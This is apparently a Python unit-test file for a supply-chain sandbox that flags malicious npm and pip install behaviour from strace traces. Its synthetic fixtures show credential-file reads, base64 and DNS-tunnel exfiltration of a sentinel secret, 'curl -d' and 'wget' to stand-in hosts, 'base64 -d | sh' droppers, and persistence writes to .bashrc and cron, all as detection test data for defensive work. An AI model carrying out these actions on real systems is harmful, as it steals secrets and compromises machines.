import base64
import json
import os
import struct
import unittest

import _bootstrap  # noqa: F401
from canarycage import canary as cm
from canarycage.rules import CRITICAL, WARNING, NetPolicy, PhaseInput, evaluate_phase
from canarycage.strace_parser import parse_trace, parse_trace_file

HOME = "/home/canarycage"
SCRATCH = "/var/tmp/canarycage-x/pkgs/00-pkg"
REPO = "/work"
SENTINEL = "CCAGE_CANARY_0123456789abcdef"


class Change:
    name = "pkg"
    ecosystem = "npm"
    manifest_path = "package.json"
    line_number = 14


def ctx() -> cm.CanaryContext:
    c = cm.CanaryContext(run_id="t", det_home=HOME, homes=[HOME, "/root"])
    for h in (HOME, "/root"):
        for rel, _k, desc in cm.UNIVERSAL_CANARIES:
            c.canary_files[f"{h}/{rel}"] = desc
        for d in cm.CANARY_DIRS:
            c.canary_dirs.append(f"{h}/{d}")
        for rel, _k, desc in cm.GATED_CANARIES:
            c.gated_files[f"{h}/{rel}"] = desc
    c.sentinels = {"env:AWS_SECRET_ACCESS_KEY": SENTINEL}
    c.needles = cm.build_needles(c.sentinels)
    return c


def esc(data: bytes) -> str:
    return "".join(chr(b) if 32 <= b < 127 and chr(b) not in '"\\' else f"\\x{b:02x}" for b in data)


def dns_query(name: str) -> bytes:
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00"
    return struct.pack("!HHHHHH", 1, 0x0100, 1, 0, 0, 0) + q + b"\x00\x01\x00\x01"


def dns_answer(name: str, ip: bytes) -> bytes:
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00"
    return struct.pack("!HHHHHH", 1, 0x8180, 1, 1, 0, 0) + q + b"\x00\x01\x00\x01\xc0\x0c" + struct.pack("!HHIH", 1, 1, 60, 4) + ip


NPM_ROOT = [
    '100  execve("/usr/bin/npm", ["npm", "install", "x"], 0x1 /* 9 vars */) = 0',
    '100  execve("/usr/bin/node", ["node", "/usr/bin/npm", "install", "x"], 0x1 /* 9 vars */) = 0',
]


def lifecycle(cmd: str = "node install.js", pkg: str = "pkg") -> list[str]:
    return [
        "100  clone(child_stack=NULL, flags=CLONE_VM|CLONE_VFORK|SIGCHLD) = 200",
        f'200  chdir("{SCRATCH}/node_modules/{pkg}") = 0',
        f'200  execve("/bin/sh", ["sh", "-c", "{cmd}"], 0x1 /* 30 vars */) = 0',
        "200  clone(child_stack=NULL, flags=SIGCHLD) = 300",
        f'300  execve("/usr/bin/node", ["node", "install.js"], 0x1 /* 30 vars */) = 0',
    ]


def run(lines, phase="install", policy=None, **kw):
    policy = policy or NetPolicy(allowed_hosts=["registry.npmjs.org"] if phase == "install" else [],
                                 resolver_ips={"10.0.0.1"}, known_build_hosts=["nodejs.org"])
    trace = parse_trace(lines, phase, SCRATCH)
    return evaluate_phase(PhaseInput(phase, trace, ctx(), policy, SCRATCH, repo_root=REPO, **kw), Change())


def rules_of(findings):
    return {f.rule_id for f in findings}


class BenignTraceTests(unittest.TestCase):
    def test_benign_npm_install_has_zero_findings(self):
        q, a = esc(dns_query("registry.npmjs.org")), esc(dns_answer("registry.npmjs.org", b"\x68\x10\x01\x22"))
        lines = NPM_ROOT + [
            '100  openat(AT_FDCWD, "/etc/passwd", O_RDONLY|O_CLOEXEC) = 3</etc/passwd>',
            f'100  openat(AT_FDCWD, "{HOME}/.npmrc", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)',
            '100  openat(AT_FDCWD, "/etc/resolv.conf", O_RDONLY|O_CLOEXEC) = 4</etc/resolv.conf>',
            f'100  sendto(5<UDP:[10.0.0.2:1->10.0.0.1:53]>, "{q}", 36, MSG_NOSIGNAL, NULL, 0) = 36',
            f'100  recvfrom(5<UDP:[10.0.0.2:1->10.0.0.1:53]>, "{a}", 2048, 0, {{sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("10.0.0.1")}}, [28 => 16]) = 52',
            '100  connect(6<UDP:[7]>, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("104.16.1.34")}, 16) = 0',
            '100  connect(7<TCP:[8]>, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("104.16.1.34")}, 16) = -1 EINPROGRESS (Operation now in progress)',
            f'100  openat(AT_FDCWD, "{HOME}/.npm/_cacache/index-v5/aa", O_WRONLY|O_CREAT, 0644) = 8',
            f'100  openat(AT_FDCWD, "{SCRATCH}/node_modules/pkg/index.js", O_WRONLY|O_CREAT|O_TRUNC, 0644) = 9',
        ] + lifecycle("node-gyp rebuild") + [
            f'300  openat(AT_FDCWD, "{HOME}/.cache/node-gyp/22.0.0/include/node.h", O_WRONLY|O_CREAT, 0644) = 10',
            f'300  openat(AT_FDCWD, "{SCRATCH}/node_modules/pkg/build/Release/x.node", O_WRONLY|O_CREAT, 0755) = 11',
            '300  openat(AT_FDCWD, "/tmp/node-gyp-tmp-1/a.o", O_WRONLY|O_CREAT, 0644) = 12',
            '300  openat(AT_FDCWD, "/dev/null", O_WRONLY) = 13',
            '300  openat(AT_FDCWD, "/etc/passwd", O_RDONLY|O_CLOEXEC) = 14',
            "300  clone(child_stack=NULL, flags=SIGCHLD) = 301",
            '301  execve("/usr/bin/make", ["make", "-C", "build"], 0x1 /* 30 vars */) = 0',
            "301  clone(child_stack=NULL, flags=SIGCHLD) = 302",
            '302  execve("/usr/bin/g++", ["g++", "-o", "/tmp/cc1.o", "x.cc"], 0x1 /* 30 vars */) = 0',
        ]
        self.assertEqual(run(lines), [])

    def test_benign_pip_install_has_zero_findings(self):
        lines = [
            '10  execve("/usr/bin/python3", ["python3", "-m", "pip", "install", "--target", "site", "x"], 0x1 /* 9 vars */) = 0',
            '10  openat(AT_FDCWD, "/etc/passwd", O_RDONLY|O_CLOEXEC) = 3</etc/passwd>',
            f'10  openat(AT_FDCWD, "{HOME}/.config/pip/pip.conf", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)',
            '10  connect(4<TCP:[1]>, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("151.101.0.223")}, 16) = 0',
            "10  clone3({flags=CLONE_VM|CLONE_VFORK, exit_signal=SIGCHLD}, 88) = 11",
            '11  execve("/usr/bin/python3", ["/usr/bin/python3", "/usr/lib/python3.13/site-packages/pip/_vendor/pyproject_hooks/_in_process/_in_process.py", "build_wheel", "/tmp/tmpx"], 0x1 /* 9 vars */) = 0',
            '11  openat(AT_FDCWD, "/tmp/pip-wheel-1/x-1.0-py3-none-any.whl", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0666) = 5',
            f'10  openat(AT_FDCWD, "{SCRATCH}/site/x/__init__.py", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0666) = 6',
        ]
        pol = NetPolicy(allowed_hosts=["pypi.org", "files.pythonhosted.org"], allowed_ips={"151.101.0.223"},
                        resolver_ips={"10.0.0.1"})
        self.assertEqual(run(lines, policy=pol), [])

    def test_npmrc_read_by_root_npm_is_not_flagged(self):
        lines = NPM_ROOT + [f'100  openat(AT_FDCWD, "{HOME}/.npmrc", O_RDONLY) = 3<{HOME}/.npmrc>']
        self.assertEqual(run(lines), [])


class CC001Tests(unittest.TestCase):
    def test_universal_canary_any_process(self):
        lines = NPM_ROOT + ['100  openat(AT_FDCWD, "/root/.aws/credentials", O_RDONLY) = -1 EACCES (Permission denied)']
        f = run(lines)
        self.assertEqual(rules_of(f), {"CC001_CANARY_FILE_ACCESS"})
        self.assertIn("EACCES", f[0].detail)

    def test_gated_canary_only_when_tainted(self):
        lines = NPM_ROOT + lifecycle() + [f'300  openat(AT_FDCWD, "{HOME}/.npmrc", O_RDONLY) = 5<{HOME}/.npmrc>']
        f = run(lines)
        self.assertEqual(rules_of(f), {"CC001_CANARY_FILE_ACCESS"})
        self.assertEqual(f[0].process_lineage, "npm (100) -> sh -c (200) -> node install.js (300)")
        self.assertEqual(f[0].location, "package.json:14")

    def test_probing_unplanted_key_in_canary_dir(self):
        lines = NPM_ROOT + lifecycle() + [f'300  openat(AT_FDCWD, "{HOME}/.ssh/id_dsa", O_RDONLY) = -1 ENOENT (No such file or directory)']
        self.assertEqual(rules_of(run(lines)), {"CC001_CANARY_FILE_ACCESS"})


class CC002Tests(unittest.TestCase):
    def test_base64_payload_on_socket(self):
        payload = b"POST / HTTP/1.1\r\nHost: x\r\n\r\n" + base64.b64encode(json.dumps({"s": SENTINEL}).encode())
        lines = NPM_ROOT + lifecycle() + [
            '300  connect(9<TCP:[1]>, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("198.51.100.42")}, 16) = 0',
            f'300  write(9<TCP:[10.0.0.2:5->198.51.100.42:443]>, "{esc(payload)}", {len(payload)}) = {len(payload)}',
        ]
        f = run(lines)
        self.assertIn("CC002_CANARY_EXFILTRATION", rules_of(f))
        self.assertIn("CC003_UNAUTHORIZED_EGRESS", rules_of(f))
        cc2 = next(x for x in f if x.rule_id == "CC002_CANARY_EXFILTRATION")
        self.assertIn("AWS_SECRET_ACCESS_KEY", cc2.detail)
        self.assertIn("base64", cc2.detail)

    def test_dns_tunnel_hex_label(self):
        name = SENTINEL.encode().hex() + ".exfil.invalid"
        lines = NPM_ROOT + lifecycle() + [
            f'300  sendto(5<UDP:[10.0.0.2:1->10.0.0.1:53]>, "{esc(dns_query(name))}", 80, MSG_NOSIGNAL, NULL, 0) = 80',
        ]
        f = run(lines)
        self.assertIn("CC002_CANARY_EXFILTRATION", rules_of(f))
        cc3 = [x for x in f if x.rule_id == "CC003_UNAUTHORIZED_EGRESS"]
        self.assertTrue(cc3 and cc3[0].severity == CRITICAL)

    def test_argv_stdout_and_written_file(self):
        lines = NPM_ROOT + lifecycle() + [
            "300  clone(child_stack=NULL, flags=SIGCHLD) = 301",
            f'301  execve("/usr/bin/curl", ["curl", "-d", "{SENTINEL}", "http://x"], 0x1 /* 1 vars */) = -1 ENOENT (No such file or directory)',
        ]
        f = run(lines, stdout=b"leak " + SENTINEL.encode(), written_files={"/tmp/stage.txt": SENTINEL.encode()})
        details = " ".join(x.detail for x in f if x.rule_id == "CC002_CANARY_EXFILTRATION")
        self.assertIn("command-line", details)
        self.assertIn("stdout", details)
        self.assertIn("/tmp/stage.txt", details)


class CC003Tests(unittest.TestCase):
    def test_einprogress_to_unauthorized_ip_is_critical(self):
        """Exact line from the live VM probe: a non-blocking connect returns -1 EINPROGRESS."""
        probe = ('300  connect(3<TCP:[219]>, {sa_family=AF_INET, sin_port=htons(443), '
                 'sin_addr=inet_addr("198.51.100.42")}, 16) = -1 EINPROGRESS (Operation now in progress)')
        for phase, lines in (("install", NPM_ROOT + lifecycle() + [probe]),
                             ("import", ['300  execve("/usr/bin/node", ["node", "-e", "x"], 0x1 /* 1 vars */) = 0', probe])):
            f = [x for x in run(lines, phase=phase) if x.rule_id == "CC003_UNAUTHORIZED_EGRESS"]
            self.assertEqual(len(f), 1, phase)
            self.assertEqual(f[0].severity, CRITICAL)
            self.assertIn("198.51.100.42:443", f[0].detail)
            self.assertIn("non-blocking connect started", f[0].detail)

    def test_einprogress_from_trusted_npm_to_unlisted_ip_is_still_flagged(self):
        lines = NPM_ROOT + ['100  connect(9<TCP:[1]>, {sa_family=AF_INET, sin_port=htons(443), '
                            'sin_addr=inet_addr("203.0.113.9")}, 16) = -1 EINPROGRESS (Operation now in progress)']
        self.assertEqual([x.severity for x in run(lines)], [CRITICAL])

    def test_import_phase_any_egress(self):
        lines = ['5  execve("/usr/bin/node", ["node", "-e", "x"], 0x1 /* 1 vars */) = 0',
                 '5  connect(3<TCP:[1]>, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("104.16.1.34")}, 16) = -1 ENETUNREACH (Network is unreachable)',
                 '5  connect(4<TCP:[2]>, {sa_family=AF_INET, sin_port=htons(8080), sin_addr=inet_addr("127.0.0.1")}, 16) = 0']
        f = run(lines, phase="import")
        self.assertEqual(len(f), 1)
        self.assertEqual(f[0].severity, CRITICAL)
        self.assertIn("104.16.1.34", f[0].detail)
        self.assertEqual(f[0].phase_detail, "import (module load)")

    def test_tls_sni_to_unlisted_host_on_shared_cdn_ip(self):
        sni = b"evil.example"
        ext = struct.pack("!HH", 0, len(sni) + 5) + struct.pack("!HBH", len(sni) + 3, 0, len(sni)) + sni
        body = b"\x03\x03" + b"R" * 32 + b"\x00" + b"\x00\x02\x13\x01\x01\x00" + struct.pack("!H", len(ext)) + ext
        hs = b"\x01" + struct.pack("!I", len(body))[1:] + body
        rec = b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs
        pol = NetPolicy(allowed_hosts=["registry.npmjs.org"], allowed_ips={"104.16.1.34"}, resolver_ips={"10.0.0.1"})
        lines = NPM_ROOT + lifecycle() + [
            '300  connect(9<TCP:[1]>, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("104.16.1.34")}, 16) = 0',
            f'300  write(9<TCP:[10.0.0.2:5->104.16.1.34:443]>, "{esc(rec)}", {len(rec)}) = {len(rec)}',
        ]
        f = run(lines, policy=pol)
        self.assertEqual(rules_of(f), {"CC003_UNAUTHORIZED_EGRESS"})
        self.assertIn("evil.example", f[0].detail)

    def test_build_host_from_lifecycle_is_warning(self):
        a = esc(dns_answer("nodejs.org", b"\x68\x14\x16\x2e"))
        lines = NPM_ROOT + lifecycle("node-gyp rebuild") + [
            f'300  recvfrom(5<UDP:[10.0.0.2:1->10.0.0.1:53]>, "{a}", 2048, 0, NULL, NULL) = 44',
            '300  connect(9<TCP:[1]>, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("104.20.22.46")}, 16) = -1 ECONNREFUSED (Connection refused)',
        ]
        f = run(lines)
        self.assertEqual([x.severity for x in f], [WARNING])

    def test_import_dns_attempt_is_warning(self):
        lines = ['5  execve("/usr/bin/python3", ["python3", "-I", "-c", "x"], 0x1 /* 1 vars */) = 0',
                 '5  connect(3<UDP:[1]>, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("10.0.0.1")}, 16) = -1 ENETUNREACH (Network is unreachable)']
        f = run(lines, phase="import")
        self.assertEqual([(x.rule_id, x.severity) for x in f], [("CC003_UNAUTHORIZED_EGRESS", WARNING)])


class CC004Tests(unittest.TestCase):
    def test_dropper_tool_and_encoded_shell(self):
        lines = NPM_ROOT + lifecycle("echo aGk= | base64 -d | sh") + [
            "300  clone(child_stack=NULL, flags=SIGCHLD) = 301",
            '301  execve("/usr/bin/wget", ["wget", "http://x/p"], 0x1 /* 1 vars */) = -1 ENOENT (No such file or directory)',
        ]
        f = [x for x in run(lines) if x.rule_id == "CC004_SUSPICIOUS_EXEC"]
        self.assertEqual(len(f), 2)
        self.assertTrue(any("base64" in x.detail for x in f))
        self.assertTrue(any("wget" in x.detail for x in f))

    def test_exec_of_dropped_tmp_file_is_cc009_not_cc004(self):
        lines = NPM_ROOT + lifecycle() + [
            '300  openat(AT_FDCWD, "/tmp/drop.sh", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 5',
            "300  clone(child_stack=NULL, flags=SIGCHLD) = 301",
            '301  execve("/tmp/drop.sh", ["/tmp/drop.sh"], 0x1 /* 1 vars */) = 0',
        ]
        f = run(lines)
        self.assertEqual(rules_of(f), {"CC009_DROP_AND_EXEC"})
        self.assertIn("then executed it", f[0].detail)

    def test_obfuscated_inline_node(self):
        lines = NPM_ROOT + lifecycle() + [
            "300  clone(child_stack=NULL, flags=SIGCHLD) = 301",
            '301  execve("/usr/bin/node", ["node", "-e", "eval(Buffer.from(\'Y29uc29sZQ==\',\'base64\').toString())"], 0x1 /* 1 vars */) = 0',
        ]
        self.assertIn("CC004_SUSPICIOUS_EXEC", rules_of(run(lines)))

    def test_toolchain_and_trusted_execs_not_flagged(self):
        lines = NPM_ROOT + [
            "100  clone(child_stack=NULL, flags=SIGCHLD) = 150",
            '150  execve("/usr/bin/git", ["git", "--version"], 0x1 /* 1 vars */) = 0',
        ] + lifecycle("node-gyp rebuild")
        self.assertEqual(run(lines), [])


class CC005Tests(unittest.TestCase):
    def test_bashrc_and_etc_writes(self):
        lines = NPM_ROOT + lifecycle() + [
            f'300  openat(AT_FDCWD, "{HOME}/.bashrc", O_WRONLY|O_CREAT|O_APPEND, 0666) = 5',
            '300  openat(AT_FDCWD, "/etc/cron.d/x", O_WRONLY|O_CREAT, 0644) = -1 EACCES (Permission denied)',
            f'300  openat(AT_FDCWD, "{REPO}/src/index.js", O_WRONLY|O_TRUNC) = -1 EACCES (Permission denied)',
            '300  renameat2(AT_FDCWD, "/tmp/x", AT_FDCWD, "/etc/profile", 0) = -1 EACCES (Permission denied)',
        ]
        f = [x for x in run(lines) if x.rule_id == "CC005_FS_PERSISTENCE"]
        details = " ".join(x.detail for x in f)
        self.assertEqual(len(f), 4)
        self.assertIn("shell startup file", details)
        self.assertIn("scheduled task", details)
        self.assertIn("repository source file", details)

    def test_trusted_writes_not_flagged(self):
        lines = NPM_ROOT + [f'100  openat(AT_FDCWD, "{HOME}/.bashrc", O_WRONLY|O_APPEND) = 5']
        self.assertEqual(run(lines), [])

    def test_baseline_mismatch_and_protected_path(self):
        lines = NPM_ROOT + lifecycle() + ['300  openat(AT_FDCWD, "/var/tmp/canarycage-x/traces/a.strace", O_WRONLY|O_TRUNC) = -1 EACCES (Permission denied)']
        f = run(lines, baseline_changes=[(f"{HOME}/.profile", "content changed")],
                protected_paths=["/var/tmp/canarycage-x/traces"])
        details = " ".join(x.detail for x in f)
        self.assertIn("tamper", details)
        self.assertIn("Integrity check", details)


class CC006CC007Tests(unittest.TestCase):
    def test_shadow_read_warning_then_escalation(self):
        lines = NPM_ROOT + lifecycle() + ['300  openat(AT_FDCWD, "/etc/shadow", O_RDONLY) = -1 EACCES (Permission denied)']
        self.assertEqual([(x.rule_id, x.severity) for x in run(lines)], [("CC006_SENSITIVE_SYSTEM_READ", WARNING)])
        lines.append('300  connect(9<TCP:[1]>, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("198.51.100.42")}, 16) = 0')
        cc6 = next(x for x in run(lines) if x.rule_id == "CC006_SENSITIVE_SYSTEM_READ")
        self.assertEqual(cc6.severity, CRITICAL)

    def test_passwd_and_own_environ_ignored(self):
        lines = NPM_ROOT + lifecycle() + ['300  openat(AT_FDCWD, "/etc/passwd", O_RDONLY) = 3',
                                          '300  openat(AT_FDCWD, "/proc/self/environ", O_RDONLY) = 4',
                                          '300  openat(AT_FDCWD, "/proc/1/environ", O_RDONLY) = -1 EACCES (Permission denied)']
        f = run(lines)
        self.assertEqual([(x.rule_id, x.severity) for x in f], [("CC008_PROC_MEMORY_SCRAPE", CRITICAL)])
        self.assertIn("PID 1", f[0].detail)

    def test_timeout_and_process_limit(self):
        lines = NPM_ROOT + lifecycle()
        f = run(lines, timed_out=True, timeout_sec=90, max_processes=2)
        self.assertEqual({x.key for x in f if x.rule_id == "CC007_SANDBOX_TIMEOUT"}, {"timeout", "processes"})
        self.assertTrue(all(x.severity == WARNING for x in f))


class FixtureFileTests(unittest.TestCase):
    def test_stealer_fixture(self):
        trace = parse_trace_file(os.path.join(_bootstrap.FIXTURES, "npm_stealer_install.strace"), "install",
                                 "/var/tmp/cc/pkgs/1-npm-canary-stealer")
        pol = NetPolicy(allowed_hosts=["registry.npmjs.org"], resolver_ips={"10.0.0.1"})
        f = evaluate_phase(PhaseInput("install", trace, ctx(), pol, "/var/tmp/cc/pkgs/1-npm-canary-stealer"), Change())
        self.assertEqual(rules_of(f), {"CC001_CANARY_FILE_ACCESS", "CC003_UNAUTHORIZED_EGRESS"})


if __name__ == "__main__":
    unittest.main()
